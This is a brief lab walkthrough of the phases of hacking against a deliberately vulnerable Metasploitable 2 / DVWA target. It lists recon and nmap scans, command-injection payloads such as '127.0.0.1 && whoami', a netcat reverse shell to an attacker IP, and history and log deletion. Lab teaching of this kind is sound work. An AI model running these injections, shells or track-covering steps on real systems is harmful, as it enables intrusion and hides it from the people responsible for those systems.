**Phases of Hacking (Metasploitable 2 - DVWA**
**Command Injection)**

**1. Reconnaissance**

This phase involves gathering information about the target system, including IP addresses,
network range, and available services


ifconfig

netdiscover

**2. Scanning**

In this phase, the attacker identifies open ports, running services, and potential

vulnerabilities in the target system.

nmap -p- 192.168.1.10

nmap -sV 192.168.1.10

**3. Gaining Access (Exploitation)**

The attacker exploits vulnerabilities such as DVWA command injection to execute

commands on the target system.

http://192.168.1.10/dvwa

127.0.0.1 && whoami

127.0.0.1 && uname -a

127.0.0.1 && ls

**4. Maintaining Access**

After gaining access, persistence techniques are used to maintain long-term access to the
compromised system.

nc -lvnp 4444

nc 192.168.1.5 4444 -e /bin/bash

**5. Covering Tracks**

The attacker removes traces of activity to avoid detection. This should only be practiced in
authorized lab environments.

history -c

rm -rf logs.txt

**Conclusion**

Understanding the phases of hacking helps security professionals defend systems by
identifying weaknesses and improving protection mechanisms.



